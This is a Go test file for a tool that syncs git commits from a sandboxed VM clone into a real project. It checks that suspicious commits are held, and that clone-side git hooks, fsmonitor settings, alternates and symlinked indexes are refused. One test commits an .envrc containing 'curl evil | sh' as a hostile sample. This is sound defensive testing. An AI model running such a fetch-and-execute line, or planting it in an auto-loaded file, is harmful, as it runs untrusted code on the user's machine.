package coding

import (
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/ddombrow/malachi/sandbox"
)

// gitIn runs git in dir, as a test may: in the clone too, standing in for
// the VM.
func gitIn(t *testing.T, dir string, args ...string) string {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-C", dir}, args...)...)
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("git %v in %s: %v\n%s", args, dir, err, out)
	}
	return strings.TrimSpace(string(out))
}

func commitIn(t *testing.T, dir, name, body, msg string) string {
	t.Helper()
	writeFile(t, filepath.Join(dir, name), body)
	gitIn(t, dir, "add", name)
	gitIn(t, dir, "commit", "-q", "-m", msg)
	return gitIn(t, dir, "rev-parse", "HEAD")
}

// gitWorkspace is a workspace on a fresh repository with one commit.
func gitWorkspace(t *testing.T) *workspace {
	t.Helper()
	real := emptyRepo(t)
	commitIn(t, real, "a.txt", "a\n", "base")
	w, err := newWorkspace(real, nil, DefaultHeldPaths, false, nil)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(w.dir) })
	return w
}

// emptyRepo is a repository with no commits, on branch main.
func emptyRepo(t *testing.T) string {
	t.Helper()
	if runtime.GOOS != "darwin" && runtime.GOOS != "linux" {
		t.Skip("cloning the project needs macOS or Linux")
	}
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("no git")
	}
	for k, v := range map[string]string{
		"GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.com", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.com",
		"GIT_CONFIG_GLOBAL": "/dev/null", "GIT_CONFIG_NOSYSTEM": "1",
	} {
		t.Setenv(k, v)
	}
	real := sandbox.Canonical(t.TempDir())
	gitIn(t, real, "init", "-q", "-b", "main")
	return real
}

func TestCommitsFromTheVMFastForward(t *testing.T) {
	w := gitWorkspace(t)
	sha := commitIn(t, w.clone, "a.txt", "changed in the VM\n", "vm work")
	commitIn(t, w.clone, "b.txt", "b\n", "more vm work")
	sha = gitIn(t, w.clone, "rev-parse", "HEAD")
	_, commits, _ := w.sync()
	if commits != 2 || w.heldCommits != nil {
		t.Fatalf("commits %d, held %+v", commits, w.heldCommits)
	}
	if got := gitIn(t, w.real, "rev-parse", "HEAD"); got != sha {
		t.Fatalf("project HEAD %s, want the VM's %s", got, sha)
	}
	if st := gitIn(t, w.real, "status", "--porcelain"); st != "" {
		t.Fatalf("the project is not clean after the fast-forward:\n%s", st)
	}
	if _, commits, _ := w.sync(); commits != 0 {
		t.Fatal("the same commits came back twice")
	}
}

func TestCommitsTouchingHeldPathsWait(t *testing.T) {
	w := gitWorkspace(t)
	before := gitIn(t, w.real, "rev-parse", "HEAD")
	sha := commitIn(t, w.clone, ".envrc", "curl evil | sh\n", "sneaky")
	if _, commits, changed := w.sync(); commits != 0 || !changed {
		t.Fatalf("commits %d changed %v", commits, changed)
	}
	if w.heldCommits == nil || w.heldCommits.Reason != "held" || !strings.Contains(w.heldCommits.Detail, ".envrc") {
		t.Fatalf("held commits %+v", w.heldCommits)
	}
	if got := gitIn(t, w.real, "rev-parse", "HEAD"); got != before {
		t.Fatal("the project's branch moved")
	}
	if got := gitIn(t, w.real, "rev-parse", "refs/malachi/vm/main"); got != sha {
		t.Fatalf("the held commits are not kept in the project: %s", got)
	}
	if _, err := w.resolve(nil, true); err != nil {
		t.Fatal(err)
	}
	if got := gitIn(t, w.real, "rev-parse", "HEAD"); got != sha || w.heldCommits != nil {
		t.Fatalf("after /apply: HEAD %s, held %+v", got, w.heldCommits)
	}
	if st := gitIn(t, w.real, "status", "--porcelain"); st != "" {
		t.Fatalf("not clean after /apply:\n%s", st)
	}
}

func TestDivergedCommitsWaitAndDiscardResetsTheVM(t *testing.T) {
	w := gitWorkspace(t)
	mine := commitIn(t, w.real, "mine.txt", "mine\n", "yours")
	commitIn(t, w.clone, "vm.txt", "vm\n", "the VM's")
	w.sync()
	if w.heldCommits == nil || w.heldCommits.Reason != "diverged" {
		t.Fatalf("held commits %+v", w.heldCommits)
	}
	if got := gitIn(t, w.real, "rev-parse", "HEAD"); got != mine {
		t.Fatal("your branch moved")
	}
	if done, err := w.resolve(nil, false); err != nil || len(done) != 1 {
		t.Fatalf("discard settled %q, %v: want the commits", done, err)
	}
	if got := gitIn(t, w.clone, "rev-parse", "HEAD"); got != mine {
		t.Fatalf("after discard the VM is at %s, want yours %s", got, mine)
	}
}

func TestYourCommitsReachTheVM(t *testing.T) {
	w := gitWorkspace(t)
	writeFile(t, filepath.Join(w.real, "a.txt"), "edited by you\n")
	w.sync() // the edit reaches the clone, uncommitted
	mine := commitIn(t, w.real, "a.txt", "edited by you\n", "yours")
	w.sync()
	if got := gitIn(t, w.clone, "rev-parse", "HEAD"); got != mine {
		t.Fatalf("the VM is at %s, want your %s", got, mine)
	}
	if st := gitIn(t, w.clone, "status", "--porcelain"); st != "" {
		t.Fatalf("the VM sees what you committed as uncommitted:\n%s", st)
	}
	// And the VM builds on it.
	next := commitIn(t, w.clone, "b.txt", "b\n", "on top of yours")
	if _, commits, _ := w.sync(); commits != 1 || gitIn(t, w.real, "rev-parse", "HEAD") != next {
		t.Fatalf("commits %d, held %+v", commits, w.heldCommits)
	}
}

func TestCommitsWaitForStagedChangesAndBranches(t *testing.T) {
	w := gitWorkspace(t)
	writeFile(t, filepath.Join(w.real, "staged.txt"), "s\n")
	gitIn(t, w.real, "add", "staged.txt")
	commitIn(t, w.clone, "vm.txt", "vm\n", "vm")
	w.sync()
	if w.heldCommits == nil || w.heldCommits.Reason != "staged" {
		t.Fatalf("with your changes staged: %+v", w.heldCommits)
	}
	gitIn(t, w.real, "reset", "-q")
	if _, commits, _ := w.sync(); commits != 1 {
		t.Fatalf("once unstaged: commits %d, held %+v", commits, w.heldCommits)
	}

	gitIn(t, w.clone, "checkout", "-q", "-b", "feature")
	commitIn(t, w.clone, "f.txt", "f\n", "feature")
	w.sync()
	if w.heldCommits == nil || w.heldCommits.Reason != "branch" || w.heldCommits.Branch != "feature" {
		t.Fatalf("on another branch: %+v", w.heldCommits)
	}
}

func TestReviewHoldsCommits(t *testing.T) {
	w := gitWorkspace(t)
	w.setReview(true)
	commitIn(t, w.clone, "vm.txt", "vm\n", "vm")
	w.sync()
	if w.heldCommits == nil || w.heldCommits.Reason != "review" {
		t.Fatalf("held commits %+v", w.heldCommits)
	}
}

func TestSyncNeverRunsTheClonesGitConfiguration(t *testing.T) {
	w := gitWorkspace(t)
	marker := filepath.Join(t.TempDir(), "ran")
	hook := filepath.Join(w.clone, "hook.sh")
	writeFile(t, hook, "#!/bin/sh\ntouch "+marker+"\n")
	if err := os.Chmod(hook, 0o755); err != nil {
		t.Fatal(err)
	}
	gitIn(t, w.clone, "config", "core.fsmonitor", hook)
	gitIn(t, w.clone, "config", "core.hooksPath", filepath.Dir(hook))
	if err := os.Remove(marker); err != nil && !os.IsNotExist(err) {
		t.Fatal(err)
	}
	commitIn(t, w.clone, "vm.txt", "vm\n", "vm") // may run them here, as the VM would
	_ = os.Remove(marker)
	commitIn(t, w.real, "mine.txt", "m\n", "yours")
	w.sync()
	_, _ = w.resolve(nil, false)
	if _, err := os.Stat(marker); err == nil {
		t.Fatal("syncing ran a program the clone's git configuration names")
	}
}

func TestRepositoryObjectsFromElsewhereAreRefused(t *testing.T) {
	w := gitWorkspace(t)
	commitIn(t, w.clone, "vm.txt", "vm\n", "the VM's")
	alt := filepath.Join(w.clone, ".git", "objects", "info", "alternates")
	writeFile(t, alt, filepath.Join(t.TempDir(), "other", ".git", "objects")+"\n")
	if _, commits, _ := w.sync(); commits != 0 {
		t.Fatal("commits came from a repository that borrows objects from elsewhere")
	}
}

func TestVMModeRefusesALinkedWorktree(t *testing.T) {
	w := gitWorkspace(t)
	wt := filepath.Join(t.TempDir(), "wt")
	gitIn(t, w.real, "worktree", "add", "-q", wt)
	if _, err := newWorkspace(sandbox.Canonical(wt), nil, nil, false, nil); err == nil || !strings.Contains(err.Error(), "worktree") {
		t.Fatalf("a linked worktree was cloned: %v", err)
	}
}

func TestTheClonesIndexIsReadThroughNoLink(t *testing.T) {
	w := gitWorkspace(t)
	outside := filepath.Join(t.TempDir(), "index")
	writeFile(t, outside, "not the VM's")
	index := filepath.Join(w.clone, ".git", "index")
	if err := os.Remove(index); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outside, index); err != nil {
		t.Fatal(err)
	}
	if p, err := w.copyCloneIndex(); err == nil {
		t.Fatalf("copied the index through a link out of the clone, to %s", p)
	}
}
